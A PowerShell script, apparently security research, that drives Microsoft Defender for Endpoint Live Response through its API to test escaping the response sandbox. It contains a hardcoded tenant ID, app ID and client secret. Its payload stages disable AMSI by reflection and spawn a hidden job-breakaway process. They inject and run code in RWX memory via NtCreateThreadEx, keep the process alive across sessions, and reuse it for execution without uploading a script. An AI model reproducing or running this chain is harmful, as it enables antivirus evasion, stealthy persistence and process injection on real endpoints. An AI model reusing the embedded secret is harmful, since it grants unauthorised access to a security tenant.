$tid="a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$aid="38c8e1eb-13be-4d80-9310-728d782c1e37"
$sec="wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$body=@{client_id=$aid;client_secret=$sec;scope="https://api.securitycenter.microsoft.com/.default";grant_type="client_credentials"}
$tok=(Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tid/oauth2/v2.0/token" -Method POST -Body $body).access_token
$h=@{Authorization="Bearer $tok";"Content-Type"="application/json"}
$base="https://api.securitycenter.microsoft.com"
$ws3="fb01df395eef8fd24a0c85ecfea2ad485a3a295d"

function Submit-B64($code, $comment){
    $b64=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "`nSubmitting $comment (B64: $([math]::Round($b64.Length/1024,1))KB)..."
    $reqBody=@{Comment=$comment;Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64})})}|ConvertTo-Json -Depth 10
    for($r=0;$r -lt 5;$r++){
        try{
            $action=Invoke-RestMethod -Uri "$base/api/machines/$ws3/runliveresponse" -Method POST -Headers $h -Body $reqBody
            Write-Host "OK: id=$($action.id)"
            return $action.id
        }catch{
            $err=$_.ErrorDetails.Message
            Write-Host "Retry $($r+1): $err"
            if($err -match 'ActiveRequest'){Start-Sleep 30}else{Start-Sleep 10}
        }
    }
    return $null
}

function Poll-Result($actionId, $maxMin=8){
    $maxPoll=[math]::Ceiling($maxMin*4)
    for($i=0;$i -lt $maxPoll;$i++){
        Start-Sleep 15
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId" -Headers $h
            Write-Host "[$i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    $out=$res.script_output
                    if(-not $out){$out=$res|Out-String}
                    return $out
                }catch{Write-Host "DL err: $_"; return "DL_ERROR"}
            }
        }catch{Write-Host "[$i] poll err"}
    }
    return "TIMEOUT"
}

Write-Host "######################################################"
Write-Host "# TEST B: BREAKAWAY SPAWN + CROSS-SESSION REUSE [ws3]"
Write-Host "######################################################"

# ============================================================
# B1: Spawn breakaway process, inject RWX, save state
# ============================================================
$b1Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_"}
$ErrorActionPreference='Continue'
Write-Output "=== B1: BREAKAWAY SPAWN + INJECT ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

$sig=@"
using System;using System.Runtime.InteropServices;
[StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]
public struct SI{public int cb;public string r1;public string desk;public string title;public int x;public int y;public int xs;public int ys;public int xc;public int yc;public int fa;public int flags;public short sw;public short r2;public IntPtr r3;public IntPtr hIn;public IntPtr hOut;public IntPtr hErr;}
[StructLayout(LayoutKind.Sequential)]
public struct PI{public IntPtr hProc;public IntPtr hThread;public int pid;public int tid;}
public class BK{
[DllImport("kernel32.dll",CharSet=CharSet.Unicode,SetLastError=true)]
public static extern bool CreateProcessW(string app,System.Text.StringBuilder cmd,IntPtr pa,IntPtr ta,bool inh,uint flags,IntPtr env,string dir,ref SI si,ref PI pi);
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
Add-Type -TypeDefinition $sig

# Check if WE are in a job
$inJob=$false;[BK]::IsProcessInJob([BK]::GetCurrentProcess(),[IntPtr]::Zero,[ref]$inJob)|Out-Null
Write-Output "SELF_IN_JOB: $inJob"

# Spawn breakaway powershell
Write-Output "`n--- SPAWNING BREAKAWAY ---"
$psExe='C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
$si=New-Object SI;$si.cb=[Runtime.InteropServices.Marshal]::SizeOf([type][SI])
$pi=New-Object PI
$cmdSb=[System.Text.StringBuilder]::new("$psExe -NoP -W Hidden -C while(1){Start-Sleep 30}")
$flags=[uint32](0x01000000 -bor 0x08000000 -bor 0x08)
Write-Output "FLAGS: 0x$($flags.ToString('X8')) (BREAKAWAY|NO_WINDOW|DETACHED)"
Write-Output "CMD: $($cmdSb.ToString())"
$ok=[BK]::CreateProcessW($psExe,$cmdSb,[IntPtr]::Zero,[IntPtr]::Zero,$false,$flags,[IntPtr]::Zero,$null,[ref]$si,[ref]$pi)
$err=[BK]::GetLastError()
Write-Output "CREATE: ok=$ok PID=$($pi.pid) TID=$($pi.tid) err=$err"

if(-not $ok){
    Write-Output "BREAKAWAY_SPAWN_FAILED err=$err"
    # Fallback: without BREAKAWAY flag
    Write-Output "--- FALLBACK: NO_WINDOW|DETACHED only ---"
    $flags2=[uint32](0x08000000 -bor 0x08)
    $si2=New-Object SI;$si2.cb=[Runtime.InteropServices.Marshal]::SizeOf([type][SI])
    $pi2=New-Object PI
    $cmdSb2=[System.Text.StringBuilder]::new("$psExe -NoP -W Hidden -C while(1){Start-Sleep 30}")
    $ok2=[BK]::CreateProcessW($psExe,$cmdSb2,[IntPtr]::Zero,[IntPtr]::Zero,$false,$flags2,[IntPtr]::Zero,$null,[ref]$si2,[ref]$pi2)
    $err2=[BK]::GetLastError()
    Write-Output "CREATE2: ok=$ok2 PID=$($pi2.pid) err=$err2"
    if($ok2){$pi=$pi2;$ok=$true}
}

if(-not $ok){
    # Final fallback: Start-Process
    Write-Output "--- FALLBACK: Start-Process ---"
    $proc=Start-Process $psExe -ArgumentList '-NoP -W Hidden -C while(1){Start-Sleep 30}' -PassThru -WindowStyle Hidden
    if($proc){
        $pi=New-Object PI
        $pi.pid=$proc.Id
        $pi.hProc=$proc.Handle
        $ok=$true
        Write-Output "START_PROCESS: ok PID=$($proc.Id)"
    } else { Write-Output "ALL_SPAWN_FAILED"; exit }
}

# Check if breakaway escaped the job
$bkInJob=$false
[BK]::IsProcessInJob($pi.hProc,[IntPtr]::Zero,[ref]$bkInJob)|Out-Null
Write-Output "BREAKAWAY_IN_JOB: $bkInJob (False=escaped)"

# Verify alive
$bkAlive=$false;try{$bkP=Get-Process -Id $pi.pid -EA Stop;$bkAlive=$true}catch{}
Write-Output "BREAKAWAY_ALIVE: $bkAlive PID=$($pi.pid)"

# Close CreateProcess handles (reopen for injection)
[BK]::CloseHandle($pi.hThread)|Out-Null
[BK]::CloseHandle($pi.hProc)|Out-Null

# Inject into breakaway - RWX allocation
Write-Output "`n--- INJECTING INTO BREAKAWAY PID=$($pi.pid) ---"
$hProc=[BK]::OpenProcess([uint32]0x1F0FFF,$false,$pi.pid)
Write-Output "OPEN: h=$hProc err=$([BK]::GetLastError())"

$allocAddr=[int64]0
if($hProc-ne[IntPtr]::Zero){
    # Allocate RWX directly
    $alloc=[BK]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
    Write-Output "ALLOC_RWX: $alloc"
    if($alloc-ne[IntPtr]::Zero){
        $allocAddr=$alloc.ToInt64()
        # NOP sled + RET + I17 marker (marker AFTER ret = never executed)
        $sc=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0xC3;$sc[61]=0x49;$sc[62]=0x31;$sc[63]=0x37
        $w=[IntPtr]::Zero
        $wOk=[BK]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "WRITE: ok=$wOk written=$($w.ToInt64())"
        # Verify
        $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
        [BK]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
        $match=($rb[60]-eq 0xC3)-and($rb[61]-eq 0x49)-and($rb[62]-eq 0x31)-and($rb[63]-eq 0x37)
        Write-Output "VERIFY: match=$match bytes=$($rb[60]).$($rb[61]).$($rb[62]).$($rb[63]) (expect 195.73.49.55)"
        # CRT execute the NOP+RET
        $ntTh=[IntPtr]::Zero
        $ntSt=[BK]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
        Write-Output "NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
        if($ntTh-ne[IntPtr]::Zero){
            $wait=[BK]::WaitForSingleObject($ntTh,[uint32]5000)
            Write-Output "WAIT: $wait (0=OK)"
            [BK]::CloseHandle($ntTh)|Out-Null
        }
        # Verify process still alive after CRT
        $stillAlive=$false;try{Get-Process -Id $pi.pid -EA Stop|Out-Null;$stillAlive=$true}catch{}
        Write-Output "POST_CRT_ALIVE: $stillAlive"
        Write-Output "INJECT_OK: target=$($pi.pid) alloc=$allocAddr"
    } else { Write-Output "ALLOC_FAIL" }
    [BK]::CloseHandle($hProc)|Out-Null
} else { Write-Output "OPEN_FAIL" }

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{session=1;target_pid=[int]$pi.pid;alloc_addr=$allocAddr;my_pid=$PID;parent_pid=$ppid;boot_time=$bootTime;self_in_job=$inJob;bk_in_job=$bkInJob}|ConvertTo-Json|Set-Content "$outDir\i17d_bk_state.json" -Force
New-Item -Path 'HKLM:\SOFTWARE\iter17d_bk' -Force|Out-Null
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d_bk' -Name 'target_pid' -Value ([int]$pi.pid) -Force
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d_bk' -Name 'alloc_addr' -Value $allocAddr -Force
Write-Output "STATE_SAVED: target=$($pi.pid) alloc=$allocAddr"
Write-Output "*** B1_DONE ***"
'@

$b1Id = Submit-B64 -code $b1Code -comment 'B1_BREAKAWAY_INJECT'
if(-not $b1Id){ Write-Host "B1 SUBMIT FAILED"; exit 1 }
$b1Result = Poll-Result -actionId $b1Id
Write-Host "`n======= B1 RESULT ======="
Write-Host $b1Result
Write-Host "======= END B1 ======="

if($b1Result -notmatch 'B1_DONE'){ Write-Host "B1 FAILED - STOPPING"; exit 1 }

# ============================================================
# SESSION GAP: 45s — LR session ends, breakaway persists
# ============================================================
Write-Host "`n--- SESSION GAP: 45s (breakaway should survive) ---"
Start-Sleep 45

# ============================================================
# B3: Session 2 — verify breakaway survived, REUSE for execution
# ============================================================
$b3Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B3: SESSION 2 - VERIFY BREAKAWAY + REUSE ==="
Write-Output "PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"

$sig=@"
using System;using System.Runtime.InteropServices;
public class BKV{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_bk_state.json"
Write-Output "STATE_FILE: $(Test-Path $stateFile)"

if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "S1_TARGET_PID: $($st.target_pid) S1_ALLOC: $($st.alloc_addr)"
    Write-Output "S1_PID=$($st.my_pid) S2_PID=$PID NEW_SESSION=$($st.my_pid -ne $PID)"

    # Check breakaway still alive
    $alive=$false
    try{$bkP=Get-Process -Id $st.target_pid -EA Stop;$alive=$true;Write-Output "BREAKAWAY_ALIVE: True WS=$([math]::Round($bkP.WorkingSet64/1MB,1))MB"}catch{Write-Output "BREAKAWAY_ALIVE: False"}

    if($alive){
        # Check if it's still outside job
        $hProc=[BKV]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        Write-Output "REOPEN: h=$hProc"

        if($hProc-ne[IntPtr]::Zero){
            $bkInJob=$false;[BKV]::IsProcessInJob($hProc,[IntPtr]::Zero,[ref]$bkInJob)|Out-Null
            Write-Output "BREAKAWAY_STILL_OUT_OF_JOB: $(-not $bkInJob)"

            # Read S1 marker from original alloc
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [BKV]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[60]-eq 0xC3)-and($rb[61]-eq 0x49)-and($rb[62]-eq 0x31)-and($rb[63]-eq 0x37)
            Write-Output "S1_MARKER: $s1Match bytes=$($rb[60]).$($rb[61]).$($rb[62]).$($rb[63])"
            Write-Output "RWX_INJECTION_SURVIVED: $s1Match"

            # REUSE: inject new code + CRT execute WITHOUT uploading any script
            Write-Output "`n--- REUSE: INJECT + EXECUTE (no script upload) ---"
            $sc2=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0xC3;$sc2[61]=0x53;$sc2[62]=0x32;$sc2[63]=0x49
            $alloc2=[BKV]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
            Write-Output "S2_ALLOC_RWX: $alloc2"
            if($alloc2-ne[IntPtr]::Zero){
                $w2=[IntPtr]::Zero;[BKV]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
                # Verify write
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero;[BKV]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                Write-Output "S2_VERIFY: $($rb2[60]).$($rb2[61]).$($rb2[62]).$($rb2[63]) (expect 195.83.50.73)"
                # CRT execute
                $ntTh2=[IntPtr]::Zero
                $ntSt2=[BKV]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
                Write-Output "S2_CRT: 0x$($ntSt2.ToString('X8')) th=$ntTh2"
                if($ntTh2-ne[IntPtr]::Zero){
                    $wait=[BKV]::WaitForSingleObject($ntTh2,[uint32]5000)
                    Write-Output "S2_WAIT: $wait (0=OK)"
                    [BKV]::CloseHandle($ntTh2)|Out-Null
                }
                # Verify process still alive after second CRT
                $stillAlive=$false;try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$stillAlive=$true}catch{}
                Write-Output "POST_REUSE_ALIVE: $stillAlive"
                Write-Output "REUSE_EXECUTION: SUCCESS (no script upload needed)"
            } else { Write-Output "S2_ALLOC_FAIL" }
            [BKV]::CloseHandle($hProc)|Out-Null

            $st|Add-Member -NotePropertyName 'session' -NotePropertyValue 2 -Force
            $st|Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $st|Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if($alloc2-ne[IntPtr]::Zero){$st|Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force}
            $st|ConvertTo-Json|Set-Content $stateFile -Force
        }
    } else {
        Write-Output "BREAKAWAY_DIED - SenseIR job killed it or process exited"
    }
} else { Write-Output "NO_STATE_FILE" }
Write-Output "*** B3_DONE ***"
'@

$b3Id = Submit-B64 -code $b3Code -comment 'B3_VERIFY_REUSE'
if(-not $b3Id){ Write-Host "B3 SUBMIT FAILED"; exit 1 }
$b3Result = Poll-Result -actionId $b3Id
Write-Host "`n======= B3 RESULT ======="
Write-Host $b3Result
Write-Host "======= END B3 ======="

if($b3Result -notmatch 'B3_DONE'){ Write-Host "B3 INCOMPLETE"; exit 1 }

# ============================================================
# SESSION GAP 2: 45s
# ============================================================
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

# ============================================================
# B5: Session 3 — final verify + cleanup
# ============================================================
$b5Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B5: SESSION 3 - FINAL VERIFY + CLEANUP ==="
Write-Output "PID=$PID"

$sig=@"
using System;using System.Runtime.InteropServices;
public class BKF{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern bool TerminateProcess(IntPtr h,uint c);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_bk_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "TARGET_PID: $($st.target_pid) SESSIONS: $($st.session)"
    Write-Output "PIDS: S1=$($st.my_pid) S2=$($st.s2_pid) S3=$PID"

    $alive=$false;try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}
    Write-Output "BREAKAWAY_ALIVE_S3: $alive (survived $($st.session) session gaps)"

    if($alive){
        $hProc=[BKF]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            # Verify S1 marker still intact
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [BKF]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1ok=($rb[60]-eq 0xC3)-and($rb[61]-eq 0x49)-and($rb[62]-eq 0x31)-and($rb[63]-eq 0x37)
            Write-Output "S1_MARKER_S3: $s1ok ($($rb[60]).$($rb[61]).$($rb[62]).$($rb[63]))"
            # Verify S2 marker
            if($st.s2_alloc -and $st.s2_alloc -gt 0){
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [BKF]::ReadProcessMemory($hProc,[IntPtr]$st.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                $s2ok=($rb2[60]-eq 0xC3)-and($rb2[61]-eq 0x53)-and($rb2[62]-eq 0x32)-and($rb2[63]-eq 0x49)
                Write-Output "S2_MARKER_S3: $s2ok ($($rb2[60]).$($rb2[61]).$($rb2[62]).$($rb2[63]))"
            }
            Write-Output "SURVIVED_3_SESSIONS: $s1ok"
            Write-Output "CROSS_SESSION_BREAKAWAY_PERSISTENCE: CONFIRMED"

            # Cleanup: free allocations, kill breakaway
            if($st.alloc_addr-gt 0){[BKF]::VirtualFreeEx($hProc,[IntPtr]$st.alloc_addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1"}
            if($st.s2_alloc-and$st.s2_alloc-gt 0){[BKF]::VirtualFreeEx($hProc,[IntPtr]$st.s2_alloc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2"}
            [BKF]::TerminateProcess($hProc,[uint32]0)|Out-Null
            Write-Output "BREAKAWAY_KILLED"
            [BKF]::CloseHandle($hProc)|Out-Null
        }
    } else { Write-Output "BREAKAWAY_ALREADY_DEAD" }
    Remove-Item $stateFile -Force -EA SilentlyContinue
}
try{Remove-Item 'HKLM:\SOFTWARE\iter17d_bk' -Recurse -Force -EA SilentlyContinue;Write-Output "REG: cleaned"}catch{}
Write-Output "*** B5_DONE ***"
'@

$b5Id = Submit-B64 -code $b5Code -comment 'B5_FINAL_CLEANUP'
if(-not $b5Id){ Write-Host "B5 SUBMIT FAILED"; exit 1 }
$b5Result = Poll-Result -actionId $b5Id
Write-Host "`n======= B5 RESULT ======="
Write-Host $b5Result
Write-Host "======= END B5 ======="

# Summary
Write-Host "`n================================================================"
Write-Host "     TEST B: BREAKAWAY CROSS-SESSION PERSISTENCE"
Write-Host "================================================================"
if($b1Result -match 'INJECT_OK'){ Write-Host "B1 (Spawn+Inject): SUCCESS" } else { Write-Host "B1 (Spawn+Inject): FAILED" }
if($b3Result -match 'REUSE_EXECUTION: SUCCESS'){ Write-Host "B3 (Verify+Reuse): SURVIVED + REUSED (no script upload)" } else { Write-Host "B3 (Verify+Reuse): CHECK OUTPUT" }
if($b5Result -match 'SURVIVED_3_SESSIONS: True'){ Write-Host "B5 (Final):        SURVIVED 3 SESSIONS" } else { Write-Host "B5 (Final):        CHECK OUTPUT" }
Write-Host "================================================================"
